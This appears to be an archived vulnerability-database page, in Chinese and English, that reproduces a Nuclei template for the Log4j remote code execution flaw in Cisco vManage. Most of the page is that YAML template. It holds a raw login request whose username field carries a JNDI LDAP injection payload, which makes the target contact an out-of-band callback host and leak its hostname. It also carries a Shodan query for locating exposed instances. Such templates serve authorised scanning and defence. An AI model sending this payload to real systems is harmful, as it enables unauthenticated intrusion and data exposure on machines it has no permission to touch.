---
title: 'cisco-vmanage-log4j-rce: Cisco vManage (Log4j) - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Cisco vManage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-vmanage-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/dczDTf-7tuFJoynaAbFPjT5C8Yhgkw4jWsfHDFc9ecX_uJzBptys6qehRFe80fa8NeTzH6oN_Q0Tm-pGsBlRPt22-tSZ89cXcFryfOHwZLzNt9-pSgg
references:
- https://bst.cisco.com/quickview/bug/CSCwa47380
- https://www.tenable.com/plugins/nessus/161212
- https://s4e.io/tools/cisco-vmanage-log4j-remote-code-execution-vulnerability-detection-scanner
- https://bst.cisco.com/quickview/bug/CSCwa47745
- https://tools.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://www.cisco.com/c/en/us/support/docs/csa/cisco-sa-vmanrce-4jtWT28P.html
- https://community.cisco.com/t5/cisco-bug-discussions/cscwa47745-evaluation-of-vmanage-for-log4j-rce/td-p/4517574
---

# cisco-vmanage-log4j-rce: Cisco vManage (Log4j) - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dczDTf-7tuFJoynaAbFPjT5C8Yhgkw4jWsfHDFc9ecX_uJzBptys6qehRFe80fa8NeTzH6oN_Q0Tm-pGsBlRPt22-tSZ89cXcFryfOHwZLzNt9-pSgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cisco vManage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cisco vManage is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials. More information is available in the cisco-sa-apache-log4j-qRuKNEbd advisory.

## PoC

```yaml
id: cisco-vmanage-log4j-rce

info:
  name: Cisco vManage (Log4j) - Remote Code Execution
  author: DhiyaneshDK
  severity: critical
  description: Cisco vManage is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials. More information is available in the cisco-sa-apache-log4j-qRuKNEbd advisory.
  reference:
    - https://www.tenable.com/plugins/nessus/161212
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"vManage"
  tags: log4j,cisco,tenable,cve,cve2021,rce,jndi,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        @timeout: 20s
        POST /j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}

        j_username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}&j_password=admin&submit=Log+In

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<title>Cisco vManage</title>'

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4b0a00483046022100dc95be69d2c104858d473dbfa3ee179eb0b2824c16a384db013ff7238c20e169022100a35cea640e662452769dceb0061ac58c08d338138788bf9629023ee7341ab976:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cisco-vmanage-log4j-rce-cisco-vmanage-log4j-remote-code-execution.yaml`](../../pocs/2025/2025_cisco-vmanage-log4j-rce-cisco-vmanage-log4j-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-vmanage-log4j-rce.yaml
- https://bst.cisco.com/quickview/bug/CSCwa47380
- https://www.tenable.com/plugins/nessus/161212
- https://s4e.io/tools/cisco-vmanage-log4j-remote-code-execution-vulnerability-detection-scanner
- https://bst.cisco.com/quickview/bug/CSCwa47745
- https://tools.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://www.cisco.com/c/en/us/support/docs/csa/cisco-sa-vmanrce-4jtWT28P.html
- https://community.cisco.com/t5/cisco-bug-discussions/cscwa47745-evaluation-of-vmanage-for-log4j-rce/td-p/4517574
